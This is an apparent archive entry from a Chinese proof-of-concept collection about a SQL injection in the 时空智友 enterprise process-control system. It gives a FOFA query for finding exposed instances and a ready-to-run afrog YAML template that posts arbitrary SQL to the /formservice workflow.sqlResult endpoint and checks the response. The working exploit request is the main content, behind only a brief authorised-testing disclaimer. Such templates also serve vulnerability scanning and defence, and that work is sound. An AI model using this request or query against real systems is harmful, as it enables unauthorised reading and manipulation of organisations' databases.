---
title: 'shikongzhiyou-formservice-sqli: 时空智友企业流程化管控系统SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 时空智友
product: shikongzhiyou formservice sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-formservice-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ciXjtpiAV-QTJuhL_wLZxAyHPNhqw5aE8Q1ghgd_cK_-N1iX3nBs487DBSn9SjkTqP99_X-WvHT_SKGtwNZ1cyPz6G5QYNzZfFaoFCODmai9SSrI15B5oYTwKC016b-d56SXL1a_tpjlBESkRIsShzg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8B%E4%BC%81%E4%B8%9A%E6%B5%81%E7%A8%8B%E5%8C%96%E7%AE%A1%E6%8E%A7%E7%B3%BB%E7%BB%9Fformservice%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2678049.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8B/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8B%E4%BC%81%E4%B8%9A%E6%B5%81%E7%A8%8B%E5%8C%96%E7%AE%A1%E6%8E%A7%E7%B3%BB%E7%BB%9FindexService.notice%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2669688.html
- https://cn-sec.com/archives/2158662.html
- https://mrxn.net/jswz/yonyou-ksoa-formservice-indexService-notice-id-sqli.html
- https://blog.csdn.net/jd_cx/article/details/148114724
---

# shikongzhiyou-formservice-sqli: 时空智友企业流程化管控系统SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ciXjtpiAV-QTJuhL_wLZxAyHPNhqw5aE8Q1ghgd_cK_-N1iX3nBs487DBSn9SjkTqP99_X-WvHT_SKGtwNZ1cyPz6G5QYNzZfFaoFCODmai9SSrI15B5oYTwKC016b-d56SXL1a_tpjlBESkRIsShzg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：shikongzhiyou formservice sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

时空智友企业信息管理系统是一个用于企业流程管理和控制的软件系统。它旨在帮助企业实现流程的规范化、自动化和优化，从而提高工作效率、降低成本并提升管理水平。时空智友企业流程化管控系统存在SQL注入漏洞，攻击者通过恶意构造的SQL查询来执行未经授权的数据库操作。当应用程序未能正确验证、转义或过滤用户提供的输入数据时，攻击者可以利用这个漏洞来执行恶意的SQL语句，从而绕过应用程序的访问控制和执行非法操作。FOFA: body="时空智友企业信息管理"

## PoC

```yaml
id: shikongzhiyou-formservice-sqli

info:
  name: 时空智友企业流程化管控系统SQL注入漏洞
  author: fgz
  severity: critical
  verified: true
  description: |-
    时空智友企业信息管理系统是一个用于企业流程管理和控制的软件系统。它旨在帮助企业实现流程的规范化、自动化和优化，从而提高工作效率、降低成本并提升管理水平。时空智友企业流程化管控系统存在SQL注入漏洞，攻击者通过恶意构造的SQL查询来执行未经授权的数据库操作。当应用程序未能正确验证、转义或过滤用户提供的输入数据时，攻击者可以利用这个漏洞来执行恶意的SQL语句，从而绕过应用程序的访问控制和执行非法操作。
    FOFA: body="时空智友企业信息管理"
  reference:
    - https://mp.weixin.qq.com/s/iluDHRYq3xGZsvIXug_t_w
  tags: shikongzhiyou,sqli
  created: 2023/09/14

rules:
  r0:
    request:
      method: POST
      path: /formservice?service=workflow.sqlResult
      headers:
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/116.0
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
        Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
        Accept-Encoding: gzip, deflate
        Connection: close
        Cookie: JSESSIONID=abcfTskygBv73ehavzoNy; __qypid=""; ecology_JSessionId=abcfTskygBv73ehavzoNy; ecology_JSessionid=abcfTskygBv73ehavzoNy
        Upgrade-Insecure-Requests: 1
        Pragma: no-cache
        Cache-Control: no-cache
        Content-Type: application/json
      body: '{"params": {"a": "11"}, "sql": "select db_name()"}'
    expression: |
      response.status == 200 && 
      response.body.bcontains(b"<root>") &&
      response.body.bcontains(b"</root>") &&
      response.headers["content-type"].contains("text/xml") &&
      response.body.bcontains(b"<?xml")

expression: r0()
```

独立文件：[`pocs/2025/2025_shikongzhiyou-formservice-sqli-时空智友企业流程化管控系统sql注入漏洞.yaml`](../../pocs/2025/2025_shikongzhiyou-formservice-sqli-时空智友企业流程化管控系统sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-formservice-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8B%E4%BC%81%E4%B8%9A%E6%B5%81%E7%A8%8B%E5%8C%96%E7%AE%A1%E6%8E%A7%E7%B3%BB%E7%BB%9Fformservice%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2678049.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8B/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8B%E4%BC%81%E4%B8%9A%E6%B5%81%E7%A8%8B%E5%8C%96%E7%AE%A1%E6%8E%A7%E7%B3%BB%E7%BB%9FindexService.notice%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2669688.html
- https://cn-sec.com/archives/2158662.html
- https://mrxn.net/jswz/yonyou-ksoa-formservice-indexService-notice-id-sqli.html
- https://blog.csdn.net/jd_cx/article/details/148114724
